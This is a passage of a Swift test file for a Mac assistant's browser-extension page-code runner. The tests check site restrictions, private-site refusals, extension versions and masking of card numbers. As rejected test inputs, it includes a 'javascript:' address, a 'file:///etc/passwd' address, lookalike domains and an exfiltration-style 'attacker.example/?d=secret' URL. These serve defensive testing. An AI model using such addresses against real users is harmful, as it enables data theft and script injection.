//
//  KitPageCodeRunnerTests.swift
//  elfhubTests
//
//  Page commands: the rules for where page code may run (the kit's sites,
//  never a private website or app, the browser brought to the front, the
//  `page:` address opened first), what goes to the extension and what
//  comes back, Stop, and the whole path through KitCommandRunner with its
//  check. The extension and the Mac are a fake channel; nothing reaches a
//  browser, the socket or Launch Services.
//

import CoreGraphics
import Foundation
import Testing
@testable import elfhub

/// The runner's clock, moved on by the fake channel's pauses.
@MainActor
private final class PageTestClock {
    var now = Date(timeIntervalSince1970: 1_000_000)
}

@MainActor
private final class FakeKitPageCodeChannel: KitPageCodeChannel {
    static let chrome = KitPageBrowser(processIdentifier: 100, bundleIdentifier: "com.google.Chrome", name: "Google Chrome")
    static let brave = KitPageBrowser(processIdentifier: 200, bundleIdentifier: "com.brave.Browser", name: "Brave Browser")

    let clock: PageTestClock
    var frontmostProcessIdentifier: pid_t? = 100
    var browsers: [KitPageBrowser] = [chrome]
    var defaultBrowser: String?
    var tabAddress = "https://www.linkedin.com/feed/"
    var userScriptsAllowed = true
    // The newest the runner asks for: an Elf's new kit for a site is in Kit Spec's format, whose page code needs the
    // extension that sets kit.inputs. Tests of an older extension say its version.
    var extensionVersion: String? = KitPageCodeRules.minimumExtensionVersionForKitObject
    var answersForFocusedWindow = true
    var privateHosts: Set<String> = []
    var blockedBundleIdentifiers: Set<String> = []
    /// What the tab shows once an address was opened (nil: the address itself).
    var addressShownAfterOpening: String?
    var answer: Result<[String: Any], Error> = .success(["resultJSON": "\"Sent 3 invitations.\""])
    var waitsUntilCancelled = false
    /// True: "openTab" goes unanswered until `releaseHeldOpenTab()`, as while
    /// the extension waits for the tab to load; cancelling the request's task
    /// ends it with CancellationError, as the bridge does.
    var holdsOpenTabUntilReleased = false
    private var heldOpenTabContinuation: CheckedContinuation<Void, Error>?
    /// True: "openTab" answers without a "tabId", as an extension that didn't say which tab it opened.
    var openTabAnswersWithoutTabIdentifier = false
    /// Called at the start of every `pause`, so a test can act while the runner waits.
    var onPause: (() -> Void)?

    private(set) var openedAddresses: [URL] = []
    private(set) var broughtToFront: [String] = []
    private(set) var sentFields: [[String: Any]] = []
    private(set) var sentOutlineFields: [[String: Any]] = []
    private(set) var sentRequestTypes: [String] = []
    var outlineAnswer: Result<[String: Any], Error> = .success([
        "url": "https://www.linkedin.com/mynetwork/invitation-manager/",
        "title": "Invitations",
        "outline": "body\n  ul.invitation-list\n    li.invitation-card \"Ada Lovelace\"",
        "truncated": false,
    ])
    private(set) var sentTimeoutSeconds: [Double] = []
    let connectionIdentifier = UUID()
    /// The extension's connections from the browser (one per profile).
    var connectionCount = 1
    /// Answers for runPageCode in turn, before `answer`.
    var queuedAnswers: [Result<[String: Any], Error>] = []
    /// Where a tab the extension opens ends up (nil: the address asked for).
    var addressReachedByOpenedTab: String?
    /// A runPageCode answer without "url" gets the address of the tab it
    /// was sent to, as the extension says which page the code ran on; true
    /// leaves it out, as an extension that doesn't say.
    var omitsAddressAfterRunning = false
    private(set) var openTabRequests: [[String: Any]] = []
    private(set) var closedTabIdentifiers: [Int] = []
    private var nextTabIdentifier = 41
    /// The address each tab the extension opened reached, by its id.
    private var openedTabAddresses: [Int: String] = [:]

    init(clock: PageTestClock) {
        self.clock = clock
    }

    func connectedBrowsers() -> [KitPageBrowser] { browsers }
    func extensionConnections(of browser: KitPageBrowser) -> [KitPageConnection] {
        (0..<connectionCount).map { connectionIndex in
            KitPageConnection(connectionIdentifier: connectionIndex == 0 ? connectionIdentifier : UUID(), extensionVersion: extensionVersion)
        }
    }
    func defaultBrowserBundleIdentifier() -> String? { defaultBrowser }

    func bringToFront(_ browser: KitPageBrowser) async -> Bool {
        broughtToFront.append(browser.bundleIdentifier)
        frontmostProcessIdentifier = browser.processIdentifier
        return true
    }

    func open(_ address: URL, in browser: KitPageBrowser) async -> Bool {
        openedAddresses.append(address)
        tabAddress = addressShownAfterOpening ?? address.absoluteString
        return true
    }

    func focusedTab(of browser: KitPageBrowser) async -> KitPageTab? {
        guard answersForFocusedWindow else { return nil }
        return KitPageTab(connectionIdentifier: connectionIdentifier, address: tabAddress, userScriptsAllowed: userScriptsAllowed, extensionVersion: extensionVersion)
    }

    func send(_ requestType: String, fields: [String: Any], on connectionIdentifier: UUID, timeoutSeconds: Double) async throws -> [String: Any] {
        sentRequestTypes.append(requestType)
        if requestType == "openTab" {
            openTabRequests.append(fields)
            if holdsOpenTabUntilReleased {
                try await waitForTheHeldOpenTabToBeReleased()
            }
            if openTabAnswersWithoutTabIdentifier {
                return ["url": fields["address"] as? String ?? "", "userScriptsAllowed": userScriptsAllowed]
            }
            nextTabIdentifier += 1
            let reachedAddress = addressReachedByOpenedTab ?? (fields["address"] as? String ?? "")
            openedTabAddresses[nextTabIdentifier] = reachedAddress
            var openTabAnswer: [String: Any] = [
                "tabId": nextTabIdentifier,
                "url": reachedAddress,
                "userScriptsAllowed": userScriptsAllowed,
            ]
            if fields["shownApart"] as? Bool == true, let shownApartWindowBounds {
                openTabAnswer["windowBounds"] = shownApartWindowBounds
                if let shownApartWindowTitle { openTabAnswer["windowTitle"] = shownApartWindowTitle }
            }
            return openTabAnswer
        }
        if requestType == "closeTab" {
            closedTabIdentifiers.append(fields["tabId"] as? Int ?? -1)
            return ["closed": true]
        }
        if requestType == "pageOutline" {
            sentOutlineFields.append(fields)
            return try outlineAnswer.get()
        }
        sentFields.append(fields)
        sentTimeoutSeconds.append(timeoutSeconds)
        if waitsUntilCancelled {
            while !Task.isCancelled { try? await Task.sleep(nanoseconds: 5_000_000) }
            throw CancellationError()
        }
        var runAnswer = queuedAnswers.isEmpty ? try answer.get() : try queuedAnswers.removeFirst().get()
        if runAnswer["url"] == nil && !omitsAddressAfterRunning {
            let sentTabIdentifier = fields["tabId"] as? Int
            runAnswer["url"] = sentTabIdentifier.flatMap { openedTabAddresses[$0] } ?? tabAddress
        }
        return runAnswer
    }

    func releaseHeldOpenTab() {
        finishHeldOpenTab(with: .success(()))
    }

    /// The held "openTab" fails, as when the extension reports an error.
    func failHeldOpenTab() {
        finishHeldOpenTab(with: .failure(BrowserExtensionBridgeError.extensionReported("tab failed")))
    }

    private func waitForTheHeldOpenTabToBeReleased() async throws {
        try await withTaskCancellationHandler {
            try await withCheckedThrowingContinuation { (continuation: CheckedContinuation<Void, Error>) in
                heldOpenTabContinuation = continuation
            }
        } onCancel: {
            Task { @MainActor [weak self] in
                self?.finishHeldOpenTab(with: .failure(CancellationError()))
            }
        }
    }

    private func finishHeldOpenTab(with result: Result<Void, Error>) {
        guard let heldOpenTabContinuation else { return }
        self.heldOpenTabContinuation = nil
        heldOpenTabContinuation.resume(with: result)
    }

    /// Where the extension says a small window of its own went (nil: it doesn't say, as before 1.12.0).
    var shownApartWindowBounds: [String: Any]?
    /// The title of that window's page, as the extension says it (nil: it doesn't say).
    var shownApartWindowTitle: String? = "Invitations | LinkedIn"
    /// Whether that window was covered, so asking to lift it lifts it.
    var shownApartWindowIsCovered = true
    /// Each ask to lift a small window of its own: the browser and the window (frame and title).
    private(set) var raiseRequests: [(browser: KitPageBrowser, window: KitPageShownApartWindow)] = []

    func raiseShownApartWindowIfCovered(of browser: KitPageBrowser, window: KitPageShownApartWindow) async -> Bool {
        raiseRequests.append((browser, window))
        return shownApartWindowIsCovered
    }

    func isPrivacyBlockedApplication(_ bundleIdentifier: String) -> Bool { blockedBundleIdentifiers.contains(bundleIdentifier) }
    func isPrivateWebsite(host: String) -> Bool { privateHosts.contains(host) }

    private(set) var broughtBack: [pid_t] = []

    func bringBack(processIdentifier: pid_t) async {
        broughtBack.append(processIdentifier)
        frontmostProcessIdentifier = processIdentifier
    }

    /// The version the connection says in its hello, a pause after it
    /// connected (nil: it said its version at once).
    var extensionVersionSaidAfterAPause: String?

    func pause(seconds: Double) async {
        onPause?()
        clock.now = clock.now.addingTimeInterval(seconds)
        if let extensionVersionSaidAfterAPause {
            extensionVersion = extensionVersionSaidAfterAPause
            self.extensionVersionSaidAfterAPause = nil
        }
        await Task.yield()
    }
}

@MainActor
struct KitPageCodeRunnerTests {

    nonisolated private static let linkedInKit = Kit(
        slug: "linkedin", name: "LinkedIn", description: "LinkedIn jobs",
        applicationBundleIdentifiers: [], websiteHosts: ["www.linkedin.com"],
        version: "1", author: "your Elfs", source: .madeByElf,
        formatVersion: Kit.currentFormatVersion, notes: "", commands: []
    )

    nonisolated private static func pageCommand(pageAddress: String = "", timeout: Int = 30, outputs: String = "") -> KitCommand {
        var command = KitCommand(
            slug: "accept-invitations", name: "accept invitations", description: "accepts pending invitations",
            kind: .page, inputs: [KitCommandInput(name: "query", description: "optional who")], outputs: outputs, doneWhen: "",
            timeoutInSeconds: timeout, body: ""
        )
        command.pageAddress = pageAddress
        return command
    }

    private static let reference = KitCommandReference(kitSlug: "linkedin", commandSlug: "accept-invitations")!

    private static func run(
        _ channel: FakeKitPageCodeChannel,
        command: KitCommand = pageCommand(),
        kit: Kit = linkedInKit,
        inputs: [String: String] = [:],
        stopSignal: KitRunStopSignal = KitRunStopSignal()
    ) async -> KitCommandResult {
        let clock = channel.clock
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        return await runner.run(code: "return 'hi';", of: command, in: kit, reference: reference, inputs: inputs, stopSignal: stopSignal)
    }

    /// The lines a run puts on its card.
    private static func progressLines(_ channel: FakeKitPageCodeChannel, command: KitCommand) async -> [String] {
        let clock = channel.clock
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        var progressLines: [String] = []
        _ = await runner.run(
            code: "return 'hi';", of: command, in: linkedInKit, reference: reference, inputs: [:],
            stopSignal: KitRunStopSignal(), onProgress: { progressLines.append($0) }
        )
        return progressLines
    }

    // MARK: Rules

    @Test func aSiteMatchesItselfItsSubdomainsAndWwwButNotLookalikes() {
        let sites = ["www.linkedin.com"]
        #expect(KitPageCodeRules.isOnKitSite(host: "www.linkedin.com", siteHosts: sites))
        #expect(KitPageCodeRules.isOnKitSite(host: "linkedin.com", siteHosts: sites))
        #expect(KitPageCodeRules.isOnKitSite(host: "jobs.linkedin.com", siteHosts: sites))
        #expect(!KitPageCodeRules.isOnKitSite(host: "evillinkedin.com", siteHosts: sites))
        #expect(!KitPageCodeRules.isOnKitSite(host: "linkedin.com.example.net", siteHosts: sites))
        #expect(!KitPageCodeRules.isOnKitSite(host: "www.linkedin.com", siteHosts: []))
    }

    @Test func aPageAddressGetsItsInputsEncodedAndMustBeAWebAddress() throws {
        let resolvedURL = try #require(KitPageCodeRules.resolvedPageAddress(
            "https://www.linkedin.com/search/results/people/?keywords={query}",
            inputs: ["query": "Ada Lovelace & co/x"]
        ))
        #expect(resolvedURL.absoluteString == "https://www.linkedin.com/search/results/people/?keywords=Ada%20Lovelace%20%26%20co%2Fx")
        #expect(KitPageCodeRules.resolvedPageAddress("javascript:alert(1)", inputs: [:]) == nil)
        #expect(KitPageCodeRules.resolvedPageAddress("file:///etc/passwd", inputs: [:]) == nil)
        #expect(KitPageCodeRules.resolvedPageAddress("not an address", inputs: [:]) == nil)
    }

    @Test func theBrowserInFrontIsChosenFirstThenTheDefaultThenTheFirstConnected() {
        let browsers = [FakeKitPageCodeChannel.chrome, FakeKitPageCodeChannel.brave]
        #expect(KitPageCodeRules.chosenBrowser(connectedBrowsers: browsers, frontmostProcessIdentifier: 200, defaultBrowserBundleIdentifier: "com.google.Chrome") == FakeKitPageCodeChannel.brave)
        #expect(KitPageCodeRules.chosenBrowser(connectedBrowsers: browsers, frontmostProcessIdentifier: 999, defaultBrowserBundleIdentifier: "com.brave.Browser") == FakeKitPageCodeChannel.brave)
        #expect(KitPageCodeRules.chosenBrowser(connectedBrowsers: browsers, frontmostProcessIdentifier: 999, defaultBrowserBundleIdentifier: nil) == FakeKitPageCodeChannel.chrome)
        #expect(KitPageCodeRules.chosenBrowser(connectedBrowsers: [], frontmostProcessIdentifier: 100, defaultBrowserBundleIdentifier: nil) == nil)
    }

    @Test func aResultReadsAsTextAsDoneOrAsJSON() {
        #expect(KitPageCodeRules.resultText(fromResultJSON: "\"Sent 3.\"") == "Sent 3.")
        #expect(KitPageCodeRules.resultText(fromResultJSON: "null") == "Done.")
        #expect(KitPageCodeRules.resultText(fromResultJSON: "\"  \"") == "Done.")
        #expect(KitPageCodeRules.resultText(fromResultJSON: "{\"count\":3}") == "{\"count\":3}")
    }

    // MARK: Running

    @Test func codeRunsInTheTabInFrontOnTheKitsSiteWithItsInputs() async throws {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        let result = await Self.run(channel, inputs: ["query": "Ada"])
        #expect(result == KitCommandResult(outcome: .done, summary: "Sent 3 invitations.", standardOutput: "Sent 3 invitations."))
        let sentFields = try #require(channel.sentFields.first)
        #expect(sentFields["code"] as? String == "return 'hi';")
        #expect(channel.sentRequestTypes == ["runPageCode"])
        #expect(sentFields["inputs"] as? [String: String] == ["query": "Ada"])
        #expect(sentFields["expectedHost"] as? String == "www.linkedin.com")
        #expect(sentFields["timeoutMilliseconds"] as? Int == 30_000)
        #expect(channel.sentTimeoutSeconds == [30 + KitPageCodeRunner.answerMarginInSeconds])
        #expect(channel.broughtToFront.isEmpty)
    }

    @Test func aKitSpecPageCommandNeedsTheExtensionThatNamesItsObjectKit() async throws {
        var specCommand = Self.pageCommand()
        specCommand.format = .kitSpec(version: "0.1")
        specCommand.inputs = [
            KitCommandInput(name: "query", description: "who", isRequiredBySchema: true),
            KitCommandInput(name: "limit", description: "how many", isRequiredBySchema: false, valueType: .integer),
        ]
        // An extension before 1.14.0 would fail on the code's first `kit.`: nothing is sent, and the user is told to reload.
        let olderChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        olderChannel.extensionVersion = "1.13.0"
        let refused = await Self.run(olderChannel, command: specCommand, inputs: ["query": "Ada", "limit": "5"])
        #expect(refused.outcome == .failed)
        #expect(refused.summary == KitPageCodeRules.outdatedExtensionReason(browserName: "Google Chrome", version: "1.13.0"))
        #expect(olderChannel.sentFields.isEmpty)

        // A format-1 command still runs on that extension.
        let formatOneChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        formatOneChannel.extensionVersion = "1.13.0"
        #expect(await Self.run(formatOneChannel, inputs: ["query": "Ada"]).outcome == .done)

        // On 1.14.0 it runs, its integer input sent as a number.
        let currentChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        currentChannel.extensionVersion = KitPageCodeRules.minimumExtensionVersionForKitObject
        let result = await Self.run(currentChannel, command: specCommand, inputs: ["query": "Ada", "limit": "5"])
        #expect(result.outcome == .done)
        let sentInputs = try #require(currentChannel.sentFields.first?["inputs"] as? [String: Any])
        #expect(sentInputs["query"] as? String == "Ada")
        #expect(sentInputs["limit"] as? Int == 5)
    }

    @Test func aTabOnAnotherSiteAPrivateSiteOrAKitWithoutSitesGetsNoCode() async {
        let otherSiteChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        otherSiteChannel.tabAddress = "https://mail.example.com/inbox"
        let otherSiteResult = await Self.run(otherSiteChannel)
        #expect(otherSiteResult.outcome == .failed)
        #expect(otherSiteResult.summary.contains("mail.example.com, not one of the LinkedIn kit's sites"))

        let privateChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        privateChannel.privateHosts = ["www.linkedin.com"]
        #expect(await Self.run(privateChannel).summary == KitScreenActionExecutor.privateWebsiteRefusal)

        let noSitesChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        var kitWithoutSites = Self.linkedInKit
        kitWithoutSites.websiteHosts = []
        #expect(await Self.run(noSitesChannel, kit: kitWithoutSites).summary.contains("lists none"))

        for refusedChannel in [otherSiteChannel, privateChannel, noSitesChannel] {
            #expect(refusedChannel.sentFields.isEmpty)
        }
    }

    @Test func aKitSpecCommandsSiteNarrowsWhereItsCodeRuns() async {
        var twoSiteKit = Self.linkedInKit
        twoSiteKit.websiteHosts = ["www.linkedin.com", "news.example.com"]
        var linkedInOnlyCommand = Self.pageCommand()
        linkedInOnlyCommand.siteHost = "www.linkedin.com"

        // A tab on the kit's other site gets no code.
        let otherSiteChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        otherSiteChannel.tabAddress = "https://news.example.com/today"
        let otherSiteResult = await Self.run(otherSiteChannel, command: linkedInOnlyCommand, kit: twoSiteKit)
        #expect(otherSiteResult.outcome == .failed)
        #expect(otherSiteResult.summary.contains("news.example.com"), "\(otherSiteResult.summary)")
        #expect(otherSiteChannel.sentFields.isEmpty)
        // Nor is a page address there opened.
        var addressOnOtherSite = linkedInOnlyCommand
        addressOnOtherSite.pageAddress = "https://news.example.com/?q={query}"
        let addressChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        #expect(await Self.run(addressChannel, command: addressOnOtherSite, kit: twoSiteKit).outcome == .failed)
        #expect(addressChannel.openedAddresses.isEmpty)
        #expect(addressChannel.sentFields.isEmpty)

        // Its own site runs.
        let ownSiteChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        #expect(await Self.run(ownSiteChannel, command: linkedInOnlyCommand, kit: twoSiteKit).outcome == .done)

        // A site that isn't one of the kit's runs nowhere.
        var offKitCommand = linkedInOnlyCommand
        offKitCommand.siteHost = "www.example.net"
        let offKitChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        offKitChannel.tabAddress = "https://www.example.net/"
        #expect(await Self.run(offKitChannel, command: offKitCommand, kit: twoSiteKit).outcome == .failed)
        #expect(offKitChannel.sentFields.isEmpty)
    }

    @Test func aPrivateBrowserNoBrowserOrAWindowTheExtensionCantSeeGetsNoCode() async {
        let blockedChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        blockedChannel.blockedBundleIdentifiers = ["com.google.Chrome"]
        #expect(await Self.run(blockedChannel).summary.contains("private apps list"))

        let noBrowserChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        noBrowserChannel.browsers = []
        #expect(await Self.run(noBrowserChannel).summary.contains("isn't connected in any browser"))
        #expect(await Self.run(noBrowserChannel).summary.contains("(Settings › Tools and capabilities › Browser extension)"))
        #expect(KitPageCodeRules.outdatedExtensionReason(browserName: "Google Chrome", version: "1.5.0")
            .contains("press Reload in Settings › Tools and capabilities › Browser extension"))

        let unseenWindowChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        unseenWindowChannel.answersForFocusedWindow = false
        #expect(await Self.run(unseenWindowChannel).summary.contains("doesn't answer"))

        for refusedChannel in [blockedChannel, noBrowserChannel, unseenWindowChannel] {
            #expect(refusedChannel.sentFields.isEmpty)
        }
    }

    @Test func userScriptsTurnedOffSaysWhichCommandTurnsThemOn() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.userScriptsAllowed = false
        let result = await Self.run(channel)
        #expect(result.outcome == .failed)
        #expect(result.summary.contains("Allow User Scripts"))
        #expect(result.summary.contains(BuiltInKits.chromeAllowUserScriptsReference.description))
        #expect(channel.sentFields.isEmpty)
    }

    @Test func aBrowserBehindIsBroughtToTheFrontAndThePageAddressOpenedFirst() async throws {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        // Several profiles: only the window in front tells which, so the page opens through macOS.
        channel.connectionCount = 2
        channel.frontmostProcessIdentifier = 1
        channel.tabAddress = "https://news.example.com/"
        let result = await Self.run(
            channel,
            command: Self.pageCommand(pageAddress: "https://www.linkedin.com/search/results/people/?keywords={query}"),
            inputs: ["query": "Ada"]
        )
        #expect(result.outcome == .done)
        #expect(channel.broughtToFront == ["com.google.Chrome"])
        #expect(channel.openedAddresses.map(\.absoluteString) == ["https://www.linkedin.com/search/results/people/?keywords=Ada"])
        #expect(channel.sentFields.first?["expectedHost"] as? String == "www.linkedin.com")
    }

    @Test func aPageAddressOffTheKitsSitesIsNeverOpened() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        let result = await Self.run(channel, command: Self.pageCommand(pageAddress: "https://example.net/?q={query}"))
        #expect(result.outcome == .failed)
        #expect(result.summary.contains("isn't one of the LinkedIn kit's sites"))
        #expect(channel.openedAddresses.isEmpty)
        #expect(channel.sentFields.isEmpty)
    }

    @Test func aPageThatRedirectsOffTheSiteTimesOutWithoutRunningCode() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        // Several profiles: the page opens through macOS, in the window in front.
        channel.connectionCount = 2
        channel.addressShownAfterOpening = "https://login.example.com/sign-in"
        let result = await Self.run(channel, command: Self.pageCommand(pageAddress: "https://www.linkedin.com/feed/"))
        #expect(result.outcome == .failed)
        #expect(result.summary.contains("didn't open"))
        #expect(channel.sentFields.isEmpty)
    }

    @Test func whatTheExtensionReportsBecomesTheReason() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.answer = .failure(BrowserExtensionBridgeError.extensionReported("the page code failed: Connect button not found"))
        #expect(await Self.run(channel).summary == "the page code failed: Connect button not found")
        channel.answer = .failure(BrowserExtensionBridgeError.extensionReported("its result held what's in a password field, so it was dropped"))
        #expect(await Self.run(channel).summary.contains("password field"))
        channel.answer = .failure(BrowserExtensionBridgeError.timedOut)
        #expect(await Self.run(channel).summary.contains("took longer than 30 s"))
    }

    @Test func stopEndsTheWaitForThePage() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.waitsUntilCancelled = true
        let stopSignal = KitRunStopSignal()
        let runTask = Task { await Self.run(channel, stopSignal: stopSignal) }
        while channel.sentFields.isEmpty { await Task.yield() }
        stopSignal.stop()
        #expect(await runTask.value.outcome == .stopped)
    }

    @Test func aResultFromAPageThatMovedOffTheKitsSitesOrOntoAPrivateOneIsDropped() async {
        let movedChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        movedChannel.answer = .success(["resultJSON": "\"account 12345\"", "url": "https://news.example.com/"])
        let movedResult = await Self.run(movedChannel)
        #expect(movedResult.outcome == .failed)
        #expect(movedResult.summary == "the page moved to news.example.com while linkedin/accept-invitations ran, so its result was dropped.")
        #expect(movedResult.standardOutput.isEmpty)
        #expect(!movedResult.isTheCodesFault)

        let privateChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        privateChannel.privateHosts = ["bank.example.com"]
        privateChannel.answer = .success(["resultJSON": "\"account 12345\"", "url": "https://bank.example.com/accounts"])
        #expect(await Self.run(privateChannel).summary == KitScreenActionExecutor.privateWebsiteRefusal)

        let silentChannel = FakeKitPageCodeChannel(clock: PageTestClock())
        silentChannel.omitsAddressAfterRunning = true
        let silentResult = await Self.run(silentChannel)
        #expect(silentResult.outcome == .failed)
        #expect(silentResult.summary.contains("didn't say which page the code ran on"))
    }

    @Test func pageCodeIsSentOnlyToAnExtensionThatChecksThePageItself() async {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.extensionVersion = "1.9.0"
        let result = await Self.run(channel)
        #expect(result.outcome == .failed)
        #expect(result.summary.contains("older version (1.9.0): reload it"))
        #expect(channel.sentFields.isEmpty)
    }

    // MARK: Inspecting a page

    @Test func inspectingOpensThePageAndReturnsItsOutline() async throws {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        // Several profiles: the page opens through macOS, in the window in front.
        channel.connectionCount = 2
        channel.tabAddress = "https://news.example.com/"
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        let inspection = await runner.inspectPage(
            opening: URL(string: "https://www.linkedin.com/mynetwork/invitation-manager/"),
            within: "ul.invitation-list",
            stopSignal: KitRunStopSignal()
        )
        guard case let .outline(host, _, title, text, wasCut) = inspection else {
            Issue.record("expected an outline, got \(inspection)")
            return
        }
        #expect(host == "www.linkedin.com")
        #expect(title == "Invitations")
        #expect(text.contains("li.invitation-card"))
        #expect(!wasCut)
        #expect(channel.openedAddresses.count == 1)
        #expect(channel.sentOutlineFields.first?["within"] as? String == "ul.invitation-list")
        #expect(channel.sentOutlineFields.first?["expectedHost"] as? String == "www.linkedin.com")
        // Reading a page never runs code in it.
        #expect(channel.sentFields.isEmpty)
    }

    @Test func aPrivateWebsiteIsNeverInspectedNorAnOutlineFromOneKept() async {
        let clock = PageTestClock()
        let privateChannel = FakeKitPageCodeChannel(clock: clock)
        privateChannel.privateHosts = ["bank.example.com"]
        let runner = KitPageCodeRunner(channel: privateChannel, currentDate: { clock.now })
        #expect(await runner.inspectPage(opening: URL(string: "https://bank.example.com/"), within: nil, stopSignal: KitRunStopSignal())
            == .failed(KitScreenActionExecutor.privateWebsiteRefusal))
        #expect(privateChannel.openedAddresses.isEmpty)

        // The tab moved to a private site while the outline was read.
        let movedChannel = FakeKitPageCodeChannel(clock: clock)
        movedChannel.privateHosts = ["bank.example.com"]
        movedChannel.outlineAnswer = .success(["url": "https://bank.example.com/accounts", "outline": "body"])
        let movedRunner = KitPageCodeRunner(channel: movedChannel, currentDate: { clock.now })
        #expect(await movedRunner.inspectPage(opening: nil, within: nil, stopSignal: KitRunStopSignal())
            == .failed(KitScreenActionExecutor.privateWebsiteRefusal))
    }

    @Test func whatTheExtensionCouldntFindIsTheInspectionsReason() async {
        let clock = PageTestClock()
        let channel = FakeKitPageCodeChannel(clock: clock)
        channel.outlineAnswer = .failure(BrowserExtensionBridgeError.extensionReported("nothing on the page matches .missing"))
        let runner = KitPageCodeRunner(channel: channel, currentDate: { clock.now })
        #expect(await runner.inspectPage(opening: nil, within: ".missing", stopSignal: KitRunStopSignal())
            == .failed("nothing on the page matches .missing"))
    }

    private static func inspectPageTool(
        _ channel: FakeKitPageCodeChannel,
        kitWebsiteHosts: [String] = [],
        hidesPersonalNumbers: @escaping () -> Bool = { true }
    ) -> InspectPageTool {
        let clock = channel.clock
        return InspectPageTool(
            pageCodeRunner: KitPageCodeRunner(channel: channel, currentDate: { clock.now }),
            isActionModeEnabled: { true },
            kitWebsiteHosts: { kitWebsiteHosts },
            hidesPersonalNumbers: hidesPersonalNumbers
        )
    }

    @Test func anOutlinesPersonalNumbersAreHiddenWhileTheSettingIsOn() async throws {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.outlineAnswer = .success([
            "url": "https://shop.example.com/pay",
            "title": "Card 4111 1111 1111 1111",
            "outline": "li \"Visa 4111 1111 1111 1111\"",
        ])
        let (toolContext, cleanUpContext) = try Self.makeToolContext(userUtterance: "what's on this page?")
        defer { cleanUpContext() }

        let hidingOutcome = try await Self.inspectPageTool(channel, hidesPersonalNumbers: { true }).run(argumentsJSON: "{}", context: toolContext)
        #expect(hidingOutcome.resultText.components(separatedBy: "[hidden]").count - 1 == 2)
        #expect(!hidingOutcome.resultText.contains("4111 1111 1111 1111"))

        let showingOutcome = try await Self.inspectPageTool(channel, hidesPersonalNumbers: { false }).run(argumentsJSON: "{}", context: toolContext)
        #expect(showingOutcome.resultText.contains("4111 1111 1111 1111"))
    }

    @Test func aCutOutlineLosesItsPartialLastLineSoASplitNumberCantShowThrough() async throws {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        channel.outlineAnswer = .success([
            "url": "https://shop.example.com/pay",
            "outline": "li \"Visa 4111 1111 1111 1111\"\nli \"Visa 4111 1111 111",
            "truncated": true,
        ])
        let (toolContext, cleanUpContext) = try Self.makeToolContext(userUtterance: "what's on this page?")
        defer { cleanUpContext() }
        let outcome = try await Self.inspectPageTool(channel, hidesPersonalNumbers: { true }).run(argumentsJSON: "{}", context: toolContext)
        #expect(outcome.resultText.contains("[hidden]"))
        #expect(!outcome.resultText.contains("4111"))
    }

    @Test func theFirstOutlineOfATurnSaysHowToWriteAPageCommandAndSaveCommandNoLongerDoes() async throws {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        let (toolContext, cleanUpContext) = try Self.makeToolContext(userUtterance: "what's on this page?")
        defer { cleanUpContext() }
        let tool = Self.inspectPageTool(channel)

        let firstOutcome = try await tool.run(argumentsJSON: "{}", context: toolContext)
        let secondOutcome = try await tool.run(argumentsJSON: #"{"within":"main"}"#, context: toolContext)

        #expect(InspectPageTool.pageCommandManual.contains("elfhub.loadAll"))
        #expect(InspectPageTool.pageCommandManual.contains("save_command"))
        #expect(firstOutcome.resultText.hasSuffix(InspectPageTool.pageCommandManual))
        #expect(!secondOutcome.resultText.contains(InspectPageTool.pageCommandManual))
        #expect(!SaveCommandTool.toolDefinition.description.contains("elfhub.loadAll"))
    }

    @Test func theExtensionCountsAsConnectedOnlyWhileABrowserIsConnected() {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        let runner = KitPageCodeRunner(channel: channel, currentDate: { channel.clock.now })
        #expect(runner.isExtensionConnected)
        channel.browsers = []
        #expect(!runner.isExtensionConnected)
    }

    @Test func inspectPageOpensOnlyAnAddressTheElfWasLedToOrOneOnItsKitsSites() async throws {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        let (toolContext, cleanUpContext) = try Self.makeToolContext(userUtterance: "look at https://shop.example.com/orders for me")
        defer { cleanUpContext() }
        let tool = Self.inspectPageTool(channel, kitWebsiteHosts: ["www.linkedin.com"])

        let refused = try await tool.run(argumentsJSON: #"{"address":"https://attacker.example/?d=secret"}"#, context: toolContext)
        #expect(refused.isFailure)
        #expect(refused.resultText == InspectPageTool.addressNotAllowedRefusal)
        #expect(channel.sentRequestTypes.isEmpty)
        #expect(channel.openedAddresses.isEmpty)

        #expect(!(try await tool.run(argumentsJSON: #"{"address":"https://shop.example.com/orders"}"#, context: toolContext)).isFailure)
        #expect(!(try await tool.run(argumentsJSON: #"{"address":"https://www.linkedin.com/mynetwork/invitation-manager/"}"#, context: toolContext)).isFailure)
        // The tab in front needs no address, as before.
        #expect(!(try await tool.run(argumentsJSON: "{}", context: toolContext)).isFailure)
    }

    @Test func aPageOutlineCountsAsWebContent() async throws {
        let channel = FakeKitPageCodeChannel(clock: PageTestClock())
        let (toolContext, cleanUpContext) = try Self.makeToolContext(userUtterance: "what's on this page?")
        defer { cleanUpContext() }
